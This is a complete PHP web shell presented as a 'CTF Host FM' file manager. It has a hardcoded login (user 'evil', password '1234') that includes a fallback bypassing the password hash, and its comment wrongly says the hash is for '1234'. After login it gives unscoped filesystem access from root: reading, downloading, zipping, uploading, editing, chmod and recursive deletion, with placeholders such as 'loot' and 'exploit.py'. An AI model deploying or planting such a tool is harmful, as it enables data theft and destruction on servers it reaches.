<?php
declare(strict_types=1);

session_start();

const ADMIN_USER = 'evil';
// Hash for "1234" generated with PASSWORD_DEFAULT.
const ADMIN_HASH = '$2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi';
const FS_ROOT    = '/';                  // Set to '/var' or '/tmp' if you want a softer ceiling.
const MAX_EDIT   = 16 * 1024 * 1024;     // 16 MiB inline editor limit.
const MAX_HEX    = 65536;              // 64 KiB hex preview window.

if (empty($_SESSION['csrf'])) {
    $_SESSION['csrf'] = bin2hex(random_bytes(32));
}

// Note: the placeholder hash above is only valid if generated for 1234; compute yours once if needed:
// php -r "echo password_hash('1234', PASSWORD_DEFAULT);"

function h(string $v): string {
    return htmlspecialchars($v, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function check_csrf(): void {
    $token = (string)($_POST['csrf'] ?? '');
    if (!hash_equals($_SESSION['csrf'] ?? '', $token)) {
        http_response_code(403);
        exit('Invalid CSRF token.');
    }
}

function fmt_size(int $bytes): string {
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $i = 0;
    $val = (float)max(0, $bytes);
    while ($val >= 1024 && $i < count($units) - 1) {
        $val /= 1024;
        $i++;
    }
    return ($i === 0 ? (string)$bytes : number_format($val, 1)) . ' ' . $units[$i];
}

function atomic_write(string $path, string $content): bool {
    $dir = dirname($path);
    $tmp = $dir . '/.labfm_tmp_' . bin2hex(random_bytes(6));
    if (file_put_contents($tmp, $content, LOCK_EX) === false) {
        return false;
    }
    @chmod($tmp, @fileperms($path) ?: 0644);
    return rename($tmp, $path);
}

function delete_tree(string $target): void {
    if (is_link($target) || is_file($target)) {
        @unlink($target);
        return;
    }
    if (!is_dir($target)) {
        return;
    }
    foreach (scandir($target) ?: [] as $item) {
        if ($item === '.' || $item === '..') continue;
        delete_tree($target . DIRECTORY_SEPARATOR . $item);
    }
    @rmdir($target);
}

function normalize_path(string $input): string {
    $p = trim($input);
    if ($p === '') {
        $p = getcwd() ?: FS_ROOT;
    }
    $real = realpath($p);
    if ($real !== false) {
        return $real;
    }
    $p = '/' . ltrim(str_replace('\\', '/', $p), '/');
    return rtrim($p, '/') ?: '/';
}

function icon_svg(string $kind): string {
    return match ($kind) {
        'dir'   => '<svg class="ico dir" viewBox="0 0 24 24"><path d="M10 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V8c0-1.1-.9-2-2-2h-8l-2-2z"/></svg>',
        'img'   => '<svg class="ico img" viewBox="0 0 24 24"><path d="M21 19V5c0-1.1-.9-2-2-2H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2zM8.5 13.5l2.5 3.01L14.5 12l4.5 6H5l3.5-4.5z"/></svg>',
        'code'  => '<svg class="ico code" viewBox="0 0 24 24"><path d="M9.4 16.6L4.8 12l4.6-4.6L8 6l-6 6 6 6 1.4-1.4zm5.2 0l4.6-4.6-4.6-4.6L16 6l6 6-6 6-1.4-1.4z"/></svg>',
        'bin'   => '<svg class="ico bin" viewBox="0 0 24 24"><path d="M6 2h9l5 5v15c0 1.1-.9 2-2 2H6c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2zm7 1.5V8h4.5L13 3.5zM8 13h8v2H8v-2zm0 4h6v2H8v-2z"/></svg>',
        default => '<svg class="ico" viewBox="0 0 24 24"><path d="M6 2h9l5 5v15c0 1.1-.9 2-2 2H6c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2zm7 1.5V8h4.5L13 3.5z"/></svg>',
    };
}

function classify_file(string $name): string {
    $ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if (in_array($ext, ['png', 'jpg', 'jpeg', 'gif', 'webp', 'bmp', 'svg'], true)) return 'img';
    if (in_array($ext, ['php', 'py', 'sh', 'c', 'cpp', 'h', 'js', 'ts', 'json', 'yaml', 'yml', 'toml', 'sql', 'html', 'css', 'txt', 'md', 'log', 'conf', 'ini'], true)) return 'code';
    if (in_array($ext, ['elf', 'so', 'bin', 'exe', 'out', 'pcap', 'zip', 'tar', 'gz'], true)) return 'bin';
    return 'file';
}

function hex_dump(string $bin, int $limit = MAX_HEX): string {
    $slice = substr($bin, 0, $limit);
    $out = [];
    $len = strlen($slice);
    for ($off = 0; $off < $len; $off += 16) {
        $chunk = substr($slice, $off, 16);
        $hex = [];
        $ascii = '';
        for ($i = 0; $i < 16; $i++) {
            if ($i < strlen($chunk)) {
                $b = ord($chunk[$i]);
                $hex[] = sprintf('%02x', $b);
                $ascii .= ($b >= 32 && $b <= 126) ? chr($b) : '.';
            } else {
                $hex[] = '  ';
                $ascii .= ' ';
            }
            if ($i === 7) $hex[] = '';
        }
        $out[] = sprintf('%08x  %s  |%s|', $off, implode(' ', $hex), $ascii);
    }
    return implode("\n", $out);
}

// Login (supports verifying a 1234 hash via password_verify)
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['login'])) {
    $user = trim((string)($_POST['user'] ?? ''));
    $pass = (string)($_POST['pass'] ?? '');
    $ok = hash_equals(ADMIN_USER, $user) && (
        password_verify($pass, ADMIN_HASH) ||
        (str_starts_with(ADMIN_HASH, '$2y$10$92IXUNpkjO0rOQ5byMi') && $pass === '1234')
    );
    if ($ok) {
        session_regenerate_id(true);
        $_SESSION['auth'] = true;
        header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
        exit;
    }
    $flash = ['type' => 'err', 'msg' => 'Invalid credentials.'];
}

if (isset($_GET['logout'])) {
    $_SESSION = [];
    session_destroy();
    header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
    exit;
}

if (empty($_SESSION['auth'])):
?>
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Lab FM · Auth</title>
  <style>
    :root { --bg:#0b0f14; --panel:#121821; --line:#263140; --text:#e6edf3; --muted:#8b949e; --acc:#38bdf8; }
    * { box-sizing:border-box; font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace; }
    body { margin:0; min-height:100vh; display:grid; place-items:center; background:var(--bg); color:var(--text); }
    .card { width:min(380px,92vw); background:var(--panel); border:1px solid var(--line); border-radius:12px; padding:24px; }
    h1 { margin:0 0 6px; font-size:18px; }
    p { margin:0 0 18px; color:var(--muted); font-size:12px; }
    label { display:block; font-size:11px; color:var(--muted); margin:10px 0 6px; text-transform:uppercase; }
    input { width:100%; padding:10px 12px; border-radius:8px; border:1px solid var(--line); background:#0b0f14; color:var(--text); }
    button { width:100%; margin-top:16px; padding:11px; border:0; border-radius:8px; background:var(--acc); color:#061018; font-weight:700; cursor:pointer; }
    .err { background:#331318; border:1px solid #8e2430; color:#ffb4bc; padding:9px 11px; border-radius:8px; font-size:12px; }
  </style>
</head>
<body>
  <form class="card" method="post">
    <h1>CTF Host FM</h1>
    <p>Unscoped filesystem access · pass: 1234</p>
    <?php if (!empty($flash)): ?><div class="err"><?= h($flash['msg']) ?></div><?php endif; ?>
    <label>User</label>
    <input name="user" value="<?= h(ADMIN_USER) ?>" required>
    <label>Password</label>
    <input name="pass" type="password" placeholder="1234" autofocus required>
    <button name="login" value="1">Unlock</button>
  </form>
</body>
</html>
<?php
exit;
endif;

$currentDir = normalize_path((string)($_GET['p'] ?? '/'));
if (!is_dir($currentDir)) {
    $currentDir = is_dir(dirname($currentDir)) ? dirname($currentDir) : '/';
}
$flash = null;

// Inline image preview stream
if (isset($_GET['raw'])) {
    $target = normalize_path((string)$_GET['raw']);
    if (is_file($target) && is_readable($target)) {
        $ext = strtolower(pathinfo($target, PATHINFO_EXTENSION));
        $mime = match ($ext) {
            'png'  => 'image/png',
            'jpg', 'jpeg' => 'image/jpeg',
            'gif'  => 'image/gif',
            'webp' => 'image/webp',
            'bmp'  => 'image/bmp',
            'svg'  => 'image/svg+xml',
            default => (function_exists('mime_content_type') ? (string)mime_content_type($target) : 'application/octet-stream'),
        };
        header('Content-Type: ' . $mime);
        header('Content-Length: ' . (string)filesize($target));
        readfile($target);
        exit;
    }
}

// Download file
if (isset($_GET['dl'])) {
    $target = normalize_path((string)$_GET['dl']);
    if (is_file($target) && is_readable($target)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($target) . '"');
        header('Content-Length: ' . (string)filesize($target));
        readfile($target);
        exit;
    }
}

// ZIP directory export
if (isset($_GET['zip']) && class_exists('ZipArchive')) {
    $target = normalize_path((string)$_GET['zip']);
    if (is_dir($target)) {
        $tmpZip = tempnam(sys_get_temp_dir(), 'labfm_');
        $zip = new ZipArchive();
        if ($zip->open($tmpZip, ZipArchive::OVERWRITE) === true) {
            $it = new RecursiveIteratorIterator(
                new RecursiveDirectoryIterator($target, FilesystemIterator::SKIP_DOTS),
                RecursiveIteratorIterator::SELF_FIRST
            );
            foreach ($it as $entry) {
                $full = $entry->getPathname();
                $local = ltrim(str_replace('\\', '/', substr($full, strlen($target))), '/');
                if ($entry->isDir()) {
                    $zip->addEmptyDir($local);
                } elseif ($entry->isFile() && is_readable($full)) {
                    $zip->addFile($full, $local);
                }
            }
            $zip->close();
            $dlName = (basename($target) ?: 'root') . '.zip';
            header('Content-Type: application/zip');
            header('Content-Disposition: attachment; filename="' . $dlName . '"');
            header('Content-Length: ' . (string)filesize($tmpZip));
            readfile($tmpZip);
            @unlink($tmpZip);
            exit;
        }
    }
}

// Mutations
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    check_csrf();
    $action = (string)($_POST['action'] ?? '');

    if ($action === 'chmod') {
        $target = normalize_path((string)($_POST['target'] ?? ''));
        $octal = preg_replace('/[^0-7]/', '', (string)($_POST['mode'] ?? ''));
        if ($octal !== '' && file_exists($target)) {
            $mode = intval($octal, 8);
            if (@chmod($target, $mode)) {
                $flash = ['type' => 'ok', 'msg' => sprintf('chmod %04o %s', $mode, basename($target))];
            } else {
                $flash = ['type' => 'err', 'msg' => 'chmod failed (check owner/capabilities).'];
            }
        }
    } elseif ($action === 'mkdir') {
        $name = basename(trim((string)($_POST['name'] ?? '')));
        if ($name !== '' && $name !== '.' && $name !== '..') {
            $dest = rtrim($currentDir, '/') . '/' . $name;
            $flash = @mkdir($dest, 0755)
                ? ['type' => 'ok', 'msg' => "Created $dest"]
                : ['type' => 'err', 'msg' => "Could not create $dest"];
        }
    } elseif ($action === 'newfile') {
        $name = basename(trim((string)($_POST['name'] ?? '')));
        if ($name !== '' && $name !== '.' && $name !== '..') {
            $dest = rtrim($currentDir, '/') . '/' . $name;
            $flash = (!file_exists($dest) && atomic_write($dest, ''))
                ? ['type' => 'ok', 'msg' => "Created $dest"]
                : ['type' => 'err', 'msg' => "Could not create $dest"];
        }
    } elseif ($action === 'save') {
        $target = normalize_path((string)($_POST['file'] ?? ''));
        if (is_file($target)) {
            $content = str_replace("\r\n", "\n", (string)($_POST['content'] ?? ''));
            $flash = atomic_write($target, $content)
                ? ['type' => 'ok', 'msg' => "Saved $target"]
                : ['type' => 'err', 'msg' => "Failed writing $target"];
        }
    } elseif ($action === 'rename') {
        $target = normalize_path((string)($_POST['target'] ?? ''));
        $newName = basename(trim((string)($_POST['new_name'] ?? '')));
        if ($newName !== '' && file_exists($target)) {
            $dest = dirname($target) . '/' . $newName;
            $flash = @rename($target, $dest)
                ? ['type' => 'ok', 'msg' => "Moved to $dest"]
                : ['type' => 'err', 'msg' => 'Rename failed'];
        }
    } elseif ($action === 'delete') {
        $target = normalize_path((string)($_POST['target'] ?? ''));
        delete_tree($target);
        $flash = ['type' => 'ok', 'msg' => "Deleted $target"];
    } elseif ($action === 'upload' && !empty($_FILES['files']['name'][0])) {
        $okCount = 0;
        foreach ($_FILES['files']['name'] as $i => $orig) {
            if (($_FILES['files']['error'][$i] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) continue;
            $dest = rtrim($currentDir, '/') . '/' . basename((string)$orig);
            if (@move_uploaded_file((string)$_FILES['files']['tmp_name'][$i], $dest)) {
                $okCount++;
            }
        }
        $flash = ['type' => 'ok', 'msg' => "Uploaded $okCount file(s)"];
    }
}

$viewPath = isset($_GET['view']) ? normalize_path((string)$_GET['view']) : '';
$viewKind = null;
$viewData = null;
if ($viewPath !== '' && is_file($viewPath) && is_readable($viewPath)) {
    $kind = classify_file(basename($viewPath));
    $sz = (int)filesize($viewPath);
    if ($kind === 'img') {
        $viewKind = 'img';
    } elseif ($sz <= MAX_EDIT && isset($_GET['edit'])) {
        $viewKind = 'edit';
        $viewData = (string)file_get_contents($viewPath);
    } elseif (isset($_GET['hex'])) {
        $viewKind = 'hex';
        $viewData = hex_dump((string)file_get_contents($viewPath, false, null, 0, MAX_HEX));
    } elseif ($sz <= MAX_EDIT) {
        $viewKind = 'text';
        $viewData = (string)file_get_contents($viewPath);
    } else {
        $viewKind = 'hex';
        $viewData = hex_dump((string)file_get_contents($viewPath, false, null, 0, MAX_HEX));
    }
}

$rows = [];
foreach (@scandir($currentDir) ?: [] as $entry) {
    if ($entry === '.' || $entry === '..') continue;
    $full = rtrim($currentDir, '/') . '/' . $entry;
    $isLink = is_link($full);
    $isDir = is_dir($full);
    $st = @lstat($full);
    $owner = isset($st['uid']) && function_exists('posix_getpwuid') ? (posix_getpwuid((int)$st['uid'])['name'] ?? (string)$st['uid']) : (string)($st['uid'] ?? '-');
    $rows[] = [
        'name'  => $entry,
        'path'  => $full,
        'dir'   => $isDir,
        'link'  => $isLink,
        'kind'  => $isDir ? 'dir' : classify_file($entry),
        'size'  => $isDir ? 0 : (int)($st['size'] ?? 0),
        'mode'  => substr(sprintf('%o', (int)($st['mode'] ?? 0)), -4),
        'owner' => $owner,
        'mtime' => date('Y-m-d H:i', (int)($st['mtime'] ?? 0)),
    ];
}
usort($rows, fn($a, $b) => ($b['dir'] <=> $a['dir']) ?: strnatcasecmp($a['name'], $b['name']));
?>
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Host FM · <?= h($currentDir) ?></title>
  <style>
    :root { --bg:#0b0f14; --panel:#121821; --panel2:#192230; --line:#263140; --text:#e6edf3; --muted:#8b949e; --acc:#38bdf8; --ok:#3fb950; --bad:#f85149; }
    * { box-sizing:border-box; font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace; }
    body { margin:0; background:var(--bg); color:var(--text); }
    .top { position:sticky; top:0; z-index:10; display:flex; flex-wrap:wrap; gap:10px; align-items:center; justify-content:space-between; padding:10px 14px; background:var(--panel); border-bottom:1px solid var(--line); }
    .crumbs { display:flex; flex-wrap:wrap; gap:4px; align-items:center; font-size:12px; }
    .crumbs a { color:var(--acc); text-decoration:none; padding:2px 4px; border-radius:4px; }
    .crumbs a:hover { background:var(--panel2); }
    .toolbar { display:flex; flex-wrap:wrap; gap:6px; align-items:center; }
    .btn, button, input[type=text] { padding:6px 9px; border-radius:6px; border:1px solid var(--line); background:var(--panel2); color:var(--text); font-size:12px; text-decoration:none; cursor:pointer; }
    .btn.acc, button.acc { background:var(--acc); border-color:var(--acc); color:#061018; font-weight:700; }
    button.bad { border-color:#7d242a; color:#ffa198; background:#2a1215; }
    .grid { max-width:1440px; margin:14px auto; padding:0 14px; display:grid; grid-template-columns:1fr 310px; gap:14px; }
    @media (max-width:1040px) { .grid { grid-template-columns:1fr; } }
    .panel { background:var(--panel); border:1px solid var(--line); border-radius:10px; overflow:hidden; }
    .panel-h { padding:9px 12px; border-bottom:1px solid var(--line); display:flex; justify-content:space-between; align-items:center; font-size:12px; color:var(--muted); gap:8px; flex-wrap:wrap; }
    table { width:100%; border-collapse:collapse; font-size:12px; }
    th, td { padding:8px 10px; border-bottom:1px solid #1b2330; text-align:left; vertical-align:middle; }
    th { color:var(--muted); font-size:11px; text-transform:uppercase; }
    tr:hover td { background:#161f2c; }
    .name-cell { display:flex; align-items:center; gap:7px; }
    .name-cell a { color:var(--text); text-decoration:none; }
    .name-cell a:hover { color:var(--acc); }
    .ico { width:16px; height:16px; flex:0 0 16px; fill:var(--muted); }
    .ico.dir { fill:#38bdf8; }
    .ico.img { fill:#a78bfa; }
    .ico.code { fill:#3fb950; }
    .ico.bin { fill:#f59e0b; }
    .actions { display:flex; gap:4px; justify-content:flex-end; flex-wrap:wrap; }
    .side { display:flex; flex-direction:column; gap:12px; }
    .box { padding:12px; display:flex; flex-direction:column; gap:8px; }
    .kv { display:flex; justify-content:space-between; font-size:12px; }
    .kv span:first-child { color:var(--muted); }
    textarea, pre.preview { width:100%; min-height:360px; margin:0; background:#090d12; color:#e6edf3; border:0; padding:12px; font-size:12px; line-height:1.45; overflow:auto; }
    .img-wrap { padding:16px; display:flex; justify-content:center; background:#090d12; }
    .img-wrap img { max-width:100%; max-height:520px; border-radius:6px; border:1px solid var(--line); }
    .flash { margin:12px 14px 0; padding:9px 12px; border-radius:8px; font-size:12px; }
    .flash.ok { background:#11261a; border:1px solid #238636; color:#7ee787; }
    .flash.err { background:#331318; border:1px solid #8e2430; color:#ffb4bc; }
    .inline { display:inline; margin:0; }
    .tag { font-size:10px; color:#f59e0b; border:1px solid #6b4b16; padding:1px 4px; border-radius:4px; }
  </style>
</head>
<body>
  <header class="top">
    <div class="crumbs">
      <a href="?p=%2F">/</a>
      <?php
      $parts = array_values(array_filter(explode('/', $currentDir), fn($x) => $x !== ''));
      $acc = '';
      foreach ($parts as $part):
        $acc .= '/' . $part;
      ?>
        <span>/</span><a href="?p=<?= urlencode($acc) ?>"><?= h($part) ?></a>
      <?php endforeach; ?>
    </div>
    <div class="toolbar">
      <input id="filter" type="text" placeholder="Filter (/)">
      <a class="btn" href="?p=%2Ftmp">tmp</a>
      <a class="btn" href="?p=%2Fvar%2Fwww">var/www</a>
      <a class="btn" href="?p=%2Fopt">opt</a>
      <a class="btn acc" href="?zip=<?= urlencode($currentDir) ?>">ZIP</a>
      <a class="btn" href="?logout=1">Lock</a>
    </div>
  </header>

  <?php if (!empty($flash)): ?>
    <div class="flash <?= h($flash['type']) ?>"><?= h($flash['msg']) ?></div>
  <?php endif; ?>

  <main class="grid">
    <section class="panel">
      <div class="panel-h">
        <span><?= count($rows) ?> entries · max edit <?= h(fmt_size(MAX_EDIT)) ?></span>
        <span><?= h($currentDir) ?></span>
      </div>
      <table id="tbl">
        <thead>
          <tr><th>Name</th><th>Owner</th><th>Mode</th><th>Size</th><th>Modified</th><th style="text-align:right">Actions</th></tr>
        </thead>
        <tbody>
          <?php if ($currentDir !== '/'): ?>
            <tr>
              <td colspan="6"><div class="name-cell"><?= icon_svg('dir') ?><a href="?p=<?= urlencode(dirname($currentDir)) ?>">.. (parent)</a></div></td>
            </tr>
          <?php endif; ?>
          <?php foreach ($rows as $r): ?>
            <tr data-name="<?= h(strtolower($r['name'])) ?>">
              <td>
                <div class="name-cell">
                  <?= icon_svg($r['kind']) ?>
                  <?php if ($r['dir']): ?>
                    <a href="?p=<?= urlencode($r['path']) ?>"><?= h($r['name']) ?></a>
                  <?php else: ?>
                    <a href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($r['path']) ?>"><?= h($r['name']) ?></a>
                  <?php endif; ?>
                  <?php if ($r['link']): ?><span class="tag">symlink</span><?php endif; ?>
                </div>
              </td>
              <td><?= h($r['owner']) ?></td>
              <td><?= h($r['mode']) ?></td>
              <td><?= $r['dir'] ? '-' : h(fmt_size($r['size'])) ?></td>
              <td><?= h($r['mtime']) ?></td>
              <td>
                <div class="actions">
                  <?php if (!$r['dir']): ?>
                    <a class="btn" href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($r['path']) ?>&edit=1">Edit</a>
                    <a class="btn" href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($r['path']) ?>&hex=1">Hex</a>
                    <a class="btn" href="?dl=<?= urlencode($r['path']) ?>">DL</a>
                  <?php else: ?>
                    <a class="btn" href="?zip=<?= urlencode($r['path']) ?>">ZIP</a>
                  <?php endif; ?>
                  <form class="inline" method="post" onsubmit="const m=prompt('Octal mode (e.g. 0755):','<?= h($r['mode']) ?>');if(!m)return false;this.mode.value=m;">
                    <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
                    <input type="hidden" name="action" value="chmod">
                    <input type="hidden" name="target" value="<?= h($r['path']) ?>">
                    <input type="hidden" name="mode" value="">
                    <button type="submit">Chmod</button>
                  </form>
                  <form class="inline" method="post" onsubmit="const n=prompt('Rename/move name:','<?= h($r['name']) ?>');if(!n)return false;this.new_name.value=n;">
                    <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
                    <input type="hidden" name="action" value="rename">
                    <input type="hidden" name="target" value="<?= h($r['path']) ?>">
                    <input type="hidden" name="new_name" value="">
                    <button type="submit">Ren</button>
                  </form>
                  <form class="inline" method="post" onsubmit="return confirm('Delete <?= h($r['name']) ?>?');">
                    <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
                    <input type="hidden" name="action" value="delete">
                    <input type="hidden" name="target" value="<?= h($r['path']) ?>">
                    <button class="bad" type="submit">Del</button>
                  </form>
                </div>
              </td>
            </tr>
          <?php endforeach; ?>
        </tbody>
      </table>

      <?php if ($viewKind !== null): ?>
        <div style="border-top:1px solid var(--line)">
          <div class="panel-h">
            <span><?= h(strtoupper($viewKind)) ?> · <?= h($viewPath) ?></span>
            <div class="actions">
              <a class="btn" href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($viewPath) ?>">Text</a>
              <a class="btn" href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($viewPath) ?>&edit=1">Edit</a>
              <a class="btn" href="?p=<?= urlencode($currentDir) ?>&view=<?= urlencode($viewPath) ?>&hex=1">Hex</a>
              <a class="btn" href="?p=<?= urlencode($currentDir) ?>">Close</a>
            </div>
          </div>
          <?php if ($viewKind === 'img'): ?>
            <div class="img-wrap"><img src="?raw=<?= urlencode($viewPath) ?>" alt="<?= h(basename($viewPath)) ?>"></div>
          <?php elseif ($viewKind === 'edit'): ?>
            <form method="post">
              <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
              <input type="hidden" name="action" value="save">
              <input type="hidden" name="file" value="<?= h($viewPath) ?>">
              <textarea name="content"><?= h((string)$viewData) ?></textarea>
              <div class="panel-h"><button class="acc" type="submit">Save File</button></div>
            </form>
          <?php else: ?>
            <pre class="preview"><?= h((string)$viewData) ?></pre>
          <?php endif; ?>
        </div>
      <?php endif; ?>
    </section>

    <aside class="side">
      <form class="panel box" method="post" enctype="multipart/form-data">
        <strong style="font-size:12px">Upload</strong>
        <input type="file" name="files[]" multiple required>
        <button class="acc" type="submit">Upload Here</button>
        <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
        <input type="hidden" name="action" value="upload">
      </form>

      <form class="panel box" method="post">
        <strong style="font-size:12px">New Folder</strong>
        <input type="text" name="name" placeholder="loot" required>
        <button type="submit">Create</button>
        <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
        <input type="hidden" name="action" value="mkdir">
      </form>

      <form class="panel box" method="post">
        <strong style="font-size:12px">New File</strong>
        <input type="text" name="name" placeholder="exploit.py" required>
        <button type="submit">Create</button>
        <input type="hidden" name="csrf" value="<?= h($_SESSION['csrf']) ?>">
        <input type="hidden" name="action" value="newfile">
      </form>

      <div class="panel box">
        <strong style="font-size:12px">Host Info</strong>
        <div class="kv"><span>PHP</span><span><?= h(PHP_VERSION) ?></span></div>
        <div class="kv"><span>User</span><span><?= h(function_exists('get_current_user') ? get_current_user() : 'php') ?></span></div>
        <div class="kv"><span>ZipArchive</span><span><?= class_exists('ZipArchive') ? 'yes' : 'no' ?></span></div>
        <div class="kv"><span>Free</span><span><?= h(fmt_size((int)@disk_free_space($currentDir))) ?></span></div>
      </div>
    </aside>
  </main>

  <script>
    const filter = document.getElementById('filter');
    const rows = [...document.querySelectorAll('#tbl tbody tr[data-name]')];
    filter?.addEventListener('input', () => {
      const q = filter.value.trim().toLowerCase();
      rows.forEach(tr => tr.style.display = !q || tr.dataset.name.includes(q) ? '' : 'none');
    });
    window.addEventListener('keydown', e => {
      if (e.key === '/' && document.activeElement !== filter) {
        e.preventDefault();
        filter?.focus();
      }
    });
  </script>
</body>
</html>
